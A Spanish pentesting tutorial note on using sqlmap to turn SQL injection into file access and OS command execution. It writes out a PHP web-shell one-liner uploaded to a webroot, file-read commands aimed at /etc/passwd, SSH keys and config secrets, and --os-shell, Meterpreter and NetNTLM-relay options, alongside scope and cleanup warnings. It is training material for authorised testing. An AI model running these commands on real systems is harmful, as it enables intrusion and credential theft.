---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "De la base de datos al sistema: lectura y escritura de ficheros, UDF, --os-shell por motor, y los artefactos exactos que deja en el servidor"
Fecha de actualización: 2026-12-14
Nota previa: "[[08 - Segundo orden y flujos multi-paso]]"
Nota siguiente: "[[10 - Automatización a escala con SQLMap]]"
Area: "[[SQLMap.base|SQLMap]]"
---

Con privilegios suficientes, una SQLi deja de ser un problema de datos y pasa a ser ejecución de código. sqlmap automatiza esa cadena, pero <mark style="background: #FF5582A6;">las condiciones que la hacen posible son las mismas que a mano</mark>: privilegio `FILE` o DBA, configuración del motor permisiva, y un destino escribible. Entender cuáles son evita horas de intentos contra un objetivo donde nunca va a funcionar.

# Primero: ¿hay condiciones?

```shell-session
$ sqlmap -r req.txt --is-dba --privileges --audit --batch
```

| Motor | Lo que hace falta | Cómo se comprueba |
| - | - | - |
| MySQL/MariaDB | Privilegio `FILE` + `secure_file_priv` vacío o apuntando al destino | `SELECT @@secure_file_priv` por `--sql-query` |
| PostgreSQL | Superusuario (o rol `pg_write_server_files` / `pg_execute_server_program`) | `--privileges` |
| MSSQL | `sysadmin`, o permiso para habilitar `xp_cmdshell` | `--is-dba` |
| Oracle | `DBA` o privilegios sobre `UTL_FILE`/Java | `--privileges` |

<mark style="background: #FFB8EBA6;">`--audit` es el atajo correcto aquí</mark>: en una sola pasada te dice qué flags de configuración están activos y qué rutas de ejecución existen para la sesión actual, en lugar de probar a ciegas y generar ruido ([[05 - Enumeración de bases de datos con SQLMap|enumeración]]).

> [!warning]+
> `current user is DBA: False` **no** cierra la puerta y `True` no la abre. Un usuario sin DBA puede tener `FILE`; y un DBA de MySQL en un contenedor con `secure_file_priv=/var/lib/mysql-files/` puede escribir pero no en el webroot. <mark style="background: #8000E1A6;">El privilegio del motor y el acceso del proceso al sistema de ficheros son dos cosas distintas</mark>, y la segunda es la que manda.

# Lectura de ficheros

```shell-session
$ sqlmap -r req.txt --file-read="/var/www/html/config.php"
$ sqlmap -r req.txt --file-read="/etc/passwd" --hex
```

El fichero se descarga a `output/<host>/files/`. Internamente usa `LOAD_FILE()` en MySQL, `pg_read_file()`/`COPY` en PostgreSQL, `OPENROWSET(BULK...)` en MSSQL. Si la extracción sale corrupta —binarios, UTF-8 raro— los interruptores son `--hex` (extrae en hexadecimal y reconstruye) y `--no-cast` (desactiva el casteo que sqlmap aplica por defecto).

Qué leer, por orden de rentabilidad: la configuración de la propia aplicación (credenciales de BD y, muy a menudo, claves de API y `SECRET_KEY`), `/etc/passwd` para enumerar usuarios, las claves SSH del usuario del servicio, y los ficheros de configuración del servidor web para localizar el **webroot** real.

# Escritura de ficheros

Mucho más restringido, porque permite RCE directo.

```shell-session
$ echo '<?php system($_GET["c"]); ?>' > s.php
$ sqlmap -r req.txt --file-write="s.php" --file-dest="/var/www/html/.well-known/s.php"
$ curl "http://host/.well-known/s.php?c=id"
```

> [!danger]+
> Escribir en el servidor del cliente es una acción **intrusiva y persistente**. En bug bounty, casi siempre fuera de alcance: <mark style="background: #FFB86CA6;">demuestra el RCE con `--os-cmd="id"` y repórtalo, no dejes una shell</mark>. En un pentest con autorización, anota ruta, nombre y hash de todo lo que subas desde el primer segundo — lo necesitarás para el informe y para la limpieza.

# `--os-shell` y compañía, por dentro

```shell-session
$ sqlmap -r req.txt --os-cmd="whoami"            # un comando suelto
$ sqlmap -r req.txt --os-shell                   # shell interactiva
$ sqlmap -r req.txt --os-pwn --msf-path=/opt/metasploit   # Meterpreter/VNC vía Metasploit
```

Cada motor usa una técnica distinta, y conviene saber cuál para interpretar los fallos:

| Motor | Técnica de `--os-shell` |
| - | - |
| **MySQL/MariaDB** | Sube un *file stager* + un backdoor al webroot (necesita `--web-root` o lo adivina), o inyecta una **UDF** compilada (`sys_exec`, `sys_eval`, `sys_bineval`) con `--udf-inject` |
| **PostgreSQL** | `COPY ... FROM PROGRAM` si es superusuario (PostgreSQL ≥ 9.3), o UDF sobre librería compartida |
| **MSSQL** | [[10 - MSSQL ejecución de comandos con xp_cmdshell\|`xp_cmdshell`]], habilitándolo con `sp_configure` si está desactivado |
| **Oracle** | Procedimientos Java o `DBMS_SCHEDULER` |

Cuando `--os-shell` devuelve `No output`, casi siempre es el canal de retorno, no la ejecución: forzar una técnica con salida fiable (`--technique=E` o `U`) lo arregla. Si el problema es localizar el webroot, `--web-root="/var/www/html"` evita la fase de adivinación (que es ruidosa: prueba rutas comunes una por una).

Opciones hermanas, para completar el mapa:

- `--sql-shell` / `--sql-query`: consola SQL sin tocar el SO — **siempre preferible** si lo que quieres es una consulta concreta.
- `--priv-esc`: intenta escalar el privilegio del proceso de BD (en Windows, vía `getsystem` de Metasploit).
- `--reg-read` / `--reg-add` / `--reg-del`: lectura y escritura del registro de Windows a través de la inyección.
- `--os-bof`: explotación de desbordamiento en procedimientos almacenados (legacy, MSSQL 2000/2005).
- `--os-smbrelay`: fuerza una autenticación SMB saliente para relay/captura — el equivalente automatizado del [[11 - MSSQL robo de hashes NetNTLM|robo de NetNTLM]].

# Los artefactos exactos que deja

Este es el apartado que falta en todo el material formativo y el que de verdad importa en un engagement. Los nombres los genera `lib/takeover/web.py`:

| Artefacto | Nombre | Qué es |
| - | - | - |
| *File stager* | `tmpu<aleatorio>.<php\|asp\|aspx\|jsp>` | Formulario de subida mínimo, el primer escalón |
| Backdoor | `tmpb<aleatorio>.<ext>` | La web shell que ejecuta los comandos |
| Ejecutable | `tmpe<aleatorio>.exe` | Binario subido en objetivos Windows |
| UDF | funciones `sys_exec`, `sys_eval`, `sys_bineval` + tabla temporal | Dentro del propio DBMS |

```shell-session
$ sqlmap -r req.txt --cleanup
[INFO] cleaning up the web files uploaded
```

> [!danger]+
> <mark style="background: #FF5582A6;">`--cleanup` no es una garantía</mark>. Lee el código: borra el stager y el backdoor **solo si sqlmap todavía conoce sus rutas** (misma sesión o sesión recuperada) y, para los artefactos del DBMS, **solo si hay stacked queries disponibles** — si no, sale sin hacer nada (`plugins/generic/misc.py`). Consecuencia práctica: si pierdes la sesión, cambias de máquina o el motor no admite consultas apiladas, los ficheros se quedan ahí.
>
> El procedimiento correcto es: anotar los nombres `tmpu*`/`tmpb*` del log **en el momento**, ejecutar `--cleanup`, y después **verificar a mano** desde la propia shell (`ls -la /var/www/html/tmp*`) que no queda nada. Una web shell olvidada en un cliente es un incidente, no un hallazgo.

# La realidad de 2026

> [!important]+
> La cadena completa hasta `--os-shell` en **MySQL** es hoy poco frecuente: exige `FILE`, `secure_file_priv` permisivo y un webroot escribible por el usuario del motor, combinación que los despliegues en contenedor y los gestionados (RDS, Cloud SQL, Aurora) rompen por defecto. <mark style="background: #8000E1A6;">Donde sigue funcionando con regularidad es en MSSQL y PostgreSQL on-premise</mark>: `xp_cmdshell` en servidores de aplicación internos y `COPY FROM PROGRAM` en bases con superusuario son hallazgos habituales en pentest interno.
>
> Y hay una vía que suele rendir más que el RCE en entornos cloud: <mark style="background: #FFB86CA6;">leer ficheros de configuración y credenciales</mark>. Un `--file-read` del `.env`, del `settings.py` o del `web.config` entrega claves de API, tokens de servicio y, con suerte, credenciales de la cuenta cloud — que escalan mucho más lejos que una shell en el contenedor de la base de datos, que normalmente no tiene nada alrededor.

Con la funcionalidad individual cubierta, queda operarla a escala: [[10 - Automatización a escala con SQLMap]].

> [!info]+ Fuentes
> - Nombres de artefactos (`tmpu`, `tmpb`, `tmpe`): `lib/takeover/web.py`. UDFs creadas: `lib/takeover/udf.py` (`sys_exec`, `sys_eval`, `sys_bineval`). Alcance y condiciones de `--cleanup`: `cleanup()` en `plugins/generic/misc.py`. Opciones de toma de control: `lib/parse/cmdline.py`. Repositorio [sqlmapproject/sqlmap](https://github.com/sqlmapproject/sqlmap) `1.10.12.28`, consultado 2026-12-14.
